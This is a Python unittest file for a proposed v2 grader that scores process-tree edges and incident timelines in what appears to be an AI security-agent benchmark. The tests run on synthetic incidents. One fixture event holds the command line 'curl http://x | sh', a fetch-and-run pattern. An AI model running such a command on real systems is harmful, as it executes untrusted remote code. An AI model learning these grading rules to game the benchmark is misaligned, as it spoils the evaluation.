"""D-249 / F-008 (PROPOSAL, owner confirms Q-D249-1 before the H3 freeze): the T2 grader v2 (sentinelai.t2_grader_v2).

score_t2_v2 = basic_tasks_v2.score_t2 except that an answered edge (p, c) with c an incident process and p its TRUE parent
(procs[c]["parent_proc_id"], what get_process_tree shows for every incident process, the root included) is correct. Recall
stays over the gold intra-incident edges; every other condition is unchanged. basic_tasks_v2 / score_t2 are not touched.
No model, no out/: synthetic incidents only.
"""
import hashlib
import inspect
import itertools
import random
import unittest

from sentinelai import basic_tasks_v2 as BT
from sentinelai import t2_grader_v2 as G

E = lambda i, ts, **kw: dict({"event_id": i, "ts_ns": ts}, **kw)   # noqa: E731
EVENTS = {"e1": E("e1", 1, exe="/usr/bin/curl", cmdline="curl http://x | sh"), "e2": E("e2", 2, exe="/bin/sh"),
          "e3": E("e3", 3, exe="/usr/bin/python3"), "e4": E("e4", 4, exe="/bin/true"), "x9": E("x9", 5)}
# the F-008 shape: the incident's root p1 has a true parent p0 OUTSIDE the incident (containerd-shim / runc in the lab)
INC = {"incident_id": "a" * 16, "event_ids": ["e1", "e2", "e3", "e4"], "falco_alert_ids": ["f1"],
       "proc_ids": ["p1", "p2", "p3"]}
PROCS = {"p0": {"parent_proc_id": "pinit"}, "p1": {"parent_proc_id": "p0"}, "p2": {"parent_proc_id": "p1"},
         "p3": {"parent_proc_id": "p2"}, "q9": {"parent_proc_id": "p0"}}
# a 4-process incident (3 gold edges): the extra true-parent edge gives v1 precision 0.75
INC4 = dict(INC, proc_ids=["p1", "p2", "p3", "p4"])
PROCS4 = dict(PROCS, p4={"parent_proc_id": "p3"})
TL = ["e1", "e2", "e3"]


def gold(inc=INC, procs=PROCS):
    return BT.t2_gold(inc, procs, EVENTS)


def tree_answer(inc=INC, procs=PROCS, timeline=TL):
    """What a contract-following agent submits: every (parent_proc_id, proc_id) row of get_process_tree."""
    return {"edges": [[procs[p]["parent_proc_id"], p] for p in inc["proc_ids"]], "timeline": list(timeline)}


class DefectPattern(unittest.TestCase):
    def test_gold_excludes_the_root_edge(self):
        self.assertEqual(gold()["edges"], [["p1", "p2"], ["p2", "p3"]])

    def test_the_f008_answer_fails_v1_and_passes_v2(self):
        for inc, procs, p1 in ((INC, PROCS, 0.6667), (INC4, PROCS4, 0.75)):
            a, g = tree_answer(inc, procs), gold(inc, procs)
            v1 = BT.score_t2(a, g, inc, EVENTS)
            self.assertFalse(v1["pass"])
            self.assertEqual((v1["edge_precision"], v1["edge_recall"]), (p1, 1.0))
            v2 = G.score_t2_v2(a, g, inc, EVENTS, procs)
            self.assertTrue(v2["pass"], v2)
            self.assertEqual((v2["edge_precision"], v2["edge_recall"], v2["edge_f1"]), (1.0, 1.0, 1.0))
            self.assertEqual(v2["true_parent_edges"], 1)
            self.assertEqual(v2["grader"], "score_t2_v2")

    def test_gold_only_answer_passes_both(self):
        a = {"edges": gold()["edges"], "timeline": TL}
        self.assertTrue(BT.score_t2(a, gold(), INC, EVENTS)["pass"])
        v2 = G.score_t2_v2(a, gold(), INC, EVENTS, PROCS)
        self.assertTrue(v2["pass"])
        self.assertEqual(v2["true_parent_edges"], 0)


class WrongEdgesStillFail(unittest.TestCase):
    def assert_fails(self, extra):
        a = dict(tree_answer(), edges=tree_answer()["edges"] + [extra])
        v2 = G.score_t2_v2(a, gold(), INC, EVENTS, PROCS)
        self.assertFalse(v2["pass"], extra)
        self.assertLess(v2["edge_precision"], 1.0, extra)

    def test_a_wrong_outside_parent_fails(self):
        self.assert_fails(["pinit", "p1"])          # outside, but not p1's true parent (its grandparent)
        self.assert_fails(["zz", "p1"])             # an invented parent

    def test_the_true_parent_of_one_process_is_not_a_parent_of_another(self):
        self.assert_fails(["p0", "p2"])             # p0 is p1's parent, not p2's

    def test_an_edge_to_a_process_outside_the_incident_fails(self):
        self.assert_fails(["p0", "q9"])             # true parent, but the child is not an incident process
        self.assert_fails(["pinit", "p0"])          # an edge entirely above the incident

    def test_reversed_and_intra_incident_wrong_edges_fail(self):
        self.assert_fails(["p1", "p0"])
        self.assert_fails(["p3", "p1"])

    def test_a_null_or_empty_parent_never_counts(self):
        procs = dict(PROCS, p1={"parent_proc_id": None})
        for bad in ([None, "p1"], ["", "p1"]):
            a = {"edges": gold()["edges"] + [bad], "timeline": TL}
            self.assertFalse(G.score_t2_v2(a, gold(), INC, EVENTS, procs)["pass"], bad)

    def test_a_process_missing_from_procs_has_no_true_parent(self):
        procs = {k: v for k, v in PROCS.items() if k != "p1"}
        g = gold(INC, procs)
        a = {"edges": g["edges"] + [["p0", "p1"]], "timeline": TL}
        self.assertFalse(G.score_t2_v2(a, g, INC, EVENTS, procs)["pass"])

    def test_the_true_parent_edge_alone_gives_no_recall(self):
        v2 = G.score_t2_v2({"edges": [["p0", "p1"]], "timeline": TL}, gold(), INC, EVENTS, PROCS)
        self.assertFalse(v2["pass"])
        self.assertEqual((v2["edge_precision"], v2["edge_recall"]), (1.0, 0.0))

    def test_recall_below_the_rule_fails(self):
        a = {"edges": [["p0", "p1"], ["p1", "p2"]], "timeline": TL}      # 1 of 2 gold edges: recall 0.5 < 0.8
        self.assertFalse(G.score_t2_v2(a, gold(), INC, EVENTS, PROCS)["pass"])


class EveryOtherConditionUnchanged(unittest.TestCase):
    def test_timeline_conditions_with_the_true_parent_edge(self):
        base = tree_answer()
        for tl in (["e2", "e1", "e3"],            # order concordance < 1
                   ["e1", "e2", "x9"],            # a foreign event
                   ["e1"],                        # fewer than 2 incident events
                   ["e3", "e4"]):                 # key recall < 0.5 (e1 / e2 carry the indicators)
            a = dict(base, timeline=tl)
            v1 = BT.score_t2(dict(a, edges=gold()["edges"]), gold(), INC, EVENTS)
            v2 = G.score_t2_v2(a, gold(), INC, EVENTS, PROCS)
            self.assertFalse(v2["pass"], tl)
            self.assertEqual(v2["pass"], v1["pass"], tl)
            for k in ("order_concordance", "key_recall", "foreign_events", "n_timeline"):
                self.assertEqual(v2[k], v1[k], (tl, k))

    def test_fewer_than_two_incident_events_fails_on_its_own(self):
        inc = dict(INC, event_ids=["e1", "e4"])            # one key event (e1): key recall alone cannot fail
        g = BT.t2_gold(inc, PROCS, EVENTS)
        self.assertEqual(g["key_events"], ["e1"])
        self.assertFalse(G.score_t2_v2(tree_answer(inc, timeline=["e1"]), g, inc, EVENTS, PROCS)["pass"])
        self.assertTrue(G.score_t2_v2(tree_answer(inc, timeline=["e1", "e4"]), g, inc, EVENTS, PROCS)["pass"])

    def test_the_true_parent_edge_never_counts_toward_recall(self):
        inc = dict(INC, proc_ids=["p1", "p2", "p3", "p4", "p5"])
        procs = dict(PROCS4, p5={"parent_proc_id": "p4"})
        g = BT.t2_gold(inc, procs, EVENTS)
        self.assertEqual(len(g["edges"]), 4)
        a = {"edges": g["edges"][:3] + [["p0", "p1"]], "timeline": TL}   # 3 of 4 gold (0.75 < 0.8) + the root edge
        v2 = G.score_t2_v2(a, g, inc, EVENTS, procs)
        self.assertFalse(v2["pass"])
        self.assertEqual((v2["edge_precision"], v2["edge_recall"], v2["edge_f1"]), (1.0, 0.75, 0.8571))
        self.assertTrue(G.score_t2_v2(dict(a, edges=g["edges"] + [["p0", "p1"]]), g, inc, EVENTS, procs)["pass"])

    def test_v2_equals_v1_on_every_answer_without_a_true_parent_edge(self):
        """Exhaustive over every edge subset of a candidate pool (no true-parent edge in it) x a set of timelines: every
        v1 field identical, the v2 extras = (grader, 0 true-parent edges)."""
        pool = [["p1", "p2"], ["p2", "p3"], ["p3", "p1"], ["pinit", "p1"], ["p1", "p0"], ["zz", "p2"], ["p0", "q9"]]
        tls = [TL, ["e2", "e1", "e3"], ["e1", "x9"], [], ["e1", "e2", "e3", "e4"], ["e3"]]
        n = 0
        for r in range(len(pool) + 1):
            for edges in itertools.combinations(pool, r):
                for tl in tls:
                    a = {"edges": [list(e) for e in edges], "timeline": tl}
                    v1, v2 = BT.score_t2(a, gold(), INC, EVENTS), G.score_t2_v2(a, gold(), INC, EVENTS, PROCS)
                    self.assertEqual({k: v2[k] for k in v1}, v1, a)
                    self.assertEqual((v2["grader"], v2["true_parent_edges"]), ("score_t2_v2", 0))
                    n += 1
        self.assertEqual(n, 2 ** len(pool) * len(tls))

    def test_with_true_parent_edges_v2_is_v1_on_the_answer_without_them(self):
        """Pass equivalence: v2(answer) == v1(answer minus its true-parent non-gold edges), on random answers."""
        rnd = random.Random(20261207)
        pool = [["p1", "p2"], ["p2", "p3"], ["p0", "p1"], ["pinit", "p1"], ["p0", "p2"], ["p3", "p1"]]
        for _ in range(400):
            edges = [e for e in pool if rnd.random() < 0.5]
            tl = rnd.sample(["e1", "e2", "e3", "e4", "x9"], rnd.randint(0, 4))
            a = {"edges": edges, "timeline": tl}
            stripped = {"edges": [e for e in edges if e != ["p0", "p1"]], "timeline": tl}
            v2 = G.score_t2_v2(a, gold(), INC, EVENTS, PROCS)
            v1s = BT.score_t2(stripped, gold(), INC, EVENTS)
            self.assertEqual(v2["pass"], v1s["pass"], a)
            self.assertEqual(v2["edge_recall"], v1s["edge_recall"], a)
            self.assertEqual(v2["true_parent_edges"], int(["p0", "p1"] in edges), a)

    def test_malformed_edges_are_ignored_as_in_v1(self):
        a = dict(tree_answer(), edges=tree_answer()["edges"] + [["p1"], "p1p2", ["a", "b", "c"], None])
        self.assertTrue(G.score_t2_v2(a, gold(), INC, EVENTS, PROCS)["pass"])
        self.assertEqual(G.score_t2_v2({}, gold(), INC, EVENTS, PROCS)["pass"], False)

    def test_inputs_are_not_mutated(self):
        a, g = tree_answer(), gold()
        snap = repr((a, g, INC, PROCS))
        G.score_t2_v2(a, g, INC, EVENTS, PROCS)
        self.assertEqual(repr((a, g, INC, PROCS)), snap)


class V1Untouched(unittest.TestCase):
    """score_t2 (and the whole basic_tasks_v2.py, pinned by every frozen DEV prereg) stays byte-identical (D-249)."""
    BASIC_TASKS_V2_SHA256 = "6117aa1292a4c9f59aed961b65f926e9da5bed279fd772be216bb6cc85e88f56"   # at c4ffa99 (§5.4 #0)

    def test_basic_tasks_v2_file_is_byte_identical(self):
        with open(BT.__file__, "rb") as fh:
            self.assertEqual(hashlib.sha256(fh.read()).hexdigest(), self.BASIC_TASKS_V2_SHA256)

    def test_v2_uses_the_v1_rule_constants(self):
        self.assertIs(G.T2_PASS, BT.T2_PASS)
        self.assertNotIn("score_t2_v2", inspect.getsource(BT))


if __name__ == "__main__":
    unittest.main()
